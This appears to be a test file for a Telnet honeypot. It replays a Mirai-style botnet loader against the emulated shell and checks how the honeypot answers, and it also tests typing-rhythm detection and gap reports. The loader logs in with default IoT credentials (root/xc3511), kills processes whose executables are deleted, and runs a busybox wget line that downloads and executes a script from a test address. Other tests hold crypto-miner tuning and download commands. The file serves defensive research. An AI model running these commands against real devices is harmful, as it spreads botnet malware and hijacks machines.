"""What the first Telnet visitors taught us, and the list of what is missing."""
import asyncio
import time
import unittest

from helper import Lab, say, sit
from room22 import story, why
from room22.families import visits
from room22.keyboard import Rhythm


class Loader:
    """The same program came from three addresses: it sends a line, and Enter in the next packet."""
    LINES = ['/bin/busybox', 'cd /proc && cat self/cmdline', "for pid in /proc/[0-9]*; do case $(ls -l $pid/exe) in *'(deleted)'*) kill -9 ${pid##*/} ;; esac; done",
             *('> %s/0 && chmod 777 %s/0 && %s/0 && cd %s/' % (d, d, d, d) for d in ('/tmp', '/var', '/var/tmp', '/dev', '/dev/shm', '/etc', '/mnt', '/usr', '/root')),
             '/bin/busybox wget http://198.18.0.9/wget.sh -O -> wget;chmod 777 wget;./wget', *['/bin/busybox'] * 8]

    async def visit(self, port, ip):
        r, w = await asyncio.open_connection('127.0.0.1', port, local_addr=(ip, 0))
        self.out = b''

        async def until(*words):
            while not any(x in self.out for x in words):
                self.out += await asyncio.wait_for(r.read(65536), 15)
            got, self.out = self.out, b''
            return got
        await until(b'login: ')
        for _ in range(4):
            w.write(b'root\r\n')
            await until(b'Password: ')
            w.write(b'xc3511\r\n')
            got = await until(b'incorrect', b'>')
            if b'>' in got:
                break
            if b'login: ' not in got.split(b'incorrect')[1]:          # the next question can come in the same packet
                await until(b'login: ')
        for line in self.LINES:
            w.write(line.encode())
            await asyncio.sleep(.1)
            w.write(b'\r\n')
            await until(b'# ')
        w.write(b'exit\r\nexit\r\n')
        await until(b'-gw>exit')
        w.close()


class Telnet(unittest.TestCase):
    def test_one_program_two_addresses(self):
        async def work():
            async with Lab(telnet_port=-1, front='gpu') as lab:
                port = lab.room.telnet.sockets[0].getsockname()[1]
                for ip in ('127.0.0.5', '127.0.0.6'):
                    await Loader().visit(port, ip)
                    await asyncio.sleep(.4)
                self.assertEqual(lab.events('bug'), [])
                self.assertEqual([e['yes'] for e in lab.events('person')], [False, False])
                self.assertNotIn('0', [e['name'] for e in lab.events('threw')])          # empty files are nothing to fight for
                self.assertEqual(lab.events('won'), [])                                 # and the same program is the same gang
                self.assertEqual(lab.room.ring.gang('127.0.0.5'), lab.room.ring.gang('127.0.0.6'))
        asyncio.run(work())

    def test_rhythm(self):
        def typing(*steps):
            r, t = Rhythm(), 100.0
            for wait, text in steps:
                t += wait
                r.note(text, t)
            return r.verdict()[0]
        self.assertIs(typing(*[(1.1, '/bin/busybox'), (.15, '\r\n')] * 9), False)
        self.assertIs(typing(*[(1.1, '/bin/busybox\r\n')] * 3), False)
        self.assertIs(typing(*[(.1 + .05 * (i % 5), c) for i, c in enumerate('uname -a\rwhoami\r')]), True)
        self.assertIsNot(typing(*[x for i in range(8) for x in ((4, 'cat /etc/passwd'), (.6 + i / 5, '\r'))]), False)      # a person who pastes, and then presses Enter


class Answers(unittest.TestCase):
    def check(self, line, *parts, role='gpu', user='root', no=()):
        sh = sit(role, user)
        out = say(sh, line)
        for p in parts:
            self.assertIn(p, out)
        for p in no:
            self.assertNotIn(p, out)
        self.assertEqual([d for k, d in sh.log if k in ('gap', 'unknown', 'bug')], [], line)

    def test_miner_settings(self):
        self.check('sysctl -w vm.nr_hugepages=1280; cat /proc/sys/vm/nr_hugepages; echo $?', 'vm.nr_hugepages = 1280\n1280\n0\n')
        self.check('sysctl -qw vm.swappiness=9; sysctl -n vm.swappiness', '9\n', no=['='])
        self.check('sysctl -w vm.swappiness; echo $?', 'must be of the form name=value\n1\n')
        self.check('sysctl -e no.such; echo $?; sysctl no.such; echo $?', '0\nsysctl: cannot stat /proc/sys/no/such: No such file or directory\n255\n')
        self.check('echo "vm.swappiness = 7" > /tmp/s; sysctl -p /tmp/s; cat /proc/sys/vm/swappiness', 'vm.swappiness = 7\n7\n')
        self.check('sysctl -w vm.swappiness=1; cat /proc/sys/vm/swappiness', 'permission denied on key "vm.swappiness"', '60\n', user='www-data')
        self.check('modprobe msr; wrmsr -a 0x1a4 0xf; echo $?', 'wrmsr: CPU 0 cannot set MSR 0x000001a4 to 0x000000000000000f\n4\n')
        self.check('apt-get install -y msr-tools >/dev/null 2>&1; rdmsr 0x1a4', 'rdmsr: CPU 0 cannot read MSR 0x000001a4', role='files')

    def test_services(self):
        self.check('systemctl list-units --all --no-pager', 'apt-daily.service', 'inactive dead', 'loaded units listed.\nTo show all', no=['Pass --all'])
        self.check('systemctl --type service --state=running', 'ssh.service', 'Pass --all', no=['inactive dead', 'apt-daily'])
        self.check('systemctl list-units "ssh*" --no-legend', 'ssh.service', no=['UNIT', 'cron'])
        self.check('systemctl list-timers', 'logrotate.timer', '7 timers listed.')
        self.check('systemctl list-timers; systemctl --all', 'dnf-makecache.timer', no=['apt-daily'], role='corp')

    def test_small_wget(self):
        self.check('cd /tmp; busybox wget http://198.18.0.9/a.sh; busybox wget http://198.18.0.9/a.sh', 'Connecting to 198.18.0.9 (198.18.0.9:80)\na.sh                 100% |*****', "wget: can't open 'a.sh': File exists", no=['Saving', 'HTTP request'])
        self.check('busybox wget -q http://198.18.0.9:81/a.sh -O - | head -1', '#!/bin/bash\n', no=['Connecting'])

    def test_public_servers(self):
        """Everybody knows 1.1.1.1, and that it has no such file. A trap that brings one says what it is."""
        self.check('cd /tmp; busybox wget http://1.1.1.1/wget.sh -O -> w; test -s w || echo empty', 'wget: server returned error: HTTP/1.1 404 Not Found', 'empty')
        self.check('wget http://1.1.1.1/x.sh; curl -s http://1.1.1.1/x.sh -o -', 'ERROR 404', '301 Moved Permanently', 'cloudflare')
        self.check('busybox tftp -g 1.1.1.1 -r t.sh; busybox ftpget 1.1.1.1 f f.sh; busybox wget http://8.8.8.8/x', 'tftp: timeout', "ftpget: can't connect to remote host (1.1.1.1)", "wget: can't connect to remote host (8.8.8.8): Connection timed out")


class Lists(unittest.TestCase):
    def one(self, ip='198.18.7.9', t=None, **kw):
        return {'t': t or time.time(), 'id': 'a' * 10, 'ip': ip, **kw}

    def test_gaps(self):
        rows = why.missing([
            self.one(ev='unknown', name='nosuch'), self.one(ev='unknown', name='mine', ip='198.18.7.1'), self.one(ev='unknown', name='test', ip='127.0.0.1'), self.one(ev='unknown', name='/ip'),
            self.one(ev='unknown', name='lockr'), self.one(ev='gap', name='sysctl', what='option', how='-w', t=1798500000), self.one(ev='limit', why='took too long', t=1798500000), self.one(ev='limit', why='took too long', t=2e9)], {'198.18.7.1'})
        self.assertEqual(sorted((r[1], r[5]) for r in rows), [('lockr', True), ('nosuch', False), ('sysctl -w', True), ('took too long', False)])

    def test_still_here(self):
        v = lambda *more, t=None: visits([self.one(t=t, ev='command', text='id'), *more])[0]
        self.assertEqual(story.lasted(v()), 'still here')
        self.assertEqual(story.lasted(v(t=time.time() - 9000)), 'cut off')
        self.assertEqual(story.lasted(v(self.one(ev='close', seconds=12.4, why='done'))), '12 s')

    def test_letters_that_are_none(self):
        """A program sends any bytes it likes, also in an address."""
        for line in ('wget http://198.18.0.9/\udcff', 'busybox wget http://198.18.0.9/\udcff', 'curl -O http://198.18.0.9/\udcff.sh; ls; file *', 'which \udcff; dpkg -S \udcff; id \udcff; ssh \udcff@build-02; ping \udcff'):
            say(sit('gpu', tty=True), line)

    def test_an_option_without_its_value(self):
        for line in ('xargs -a', 'xargs -P', 'choom -n'):
            self.assertIn('option requires an argument', say(sit('gpu'), line), line)


if __name__ == '__main__':
    unittest.main()
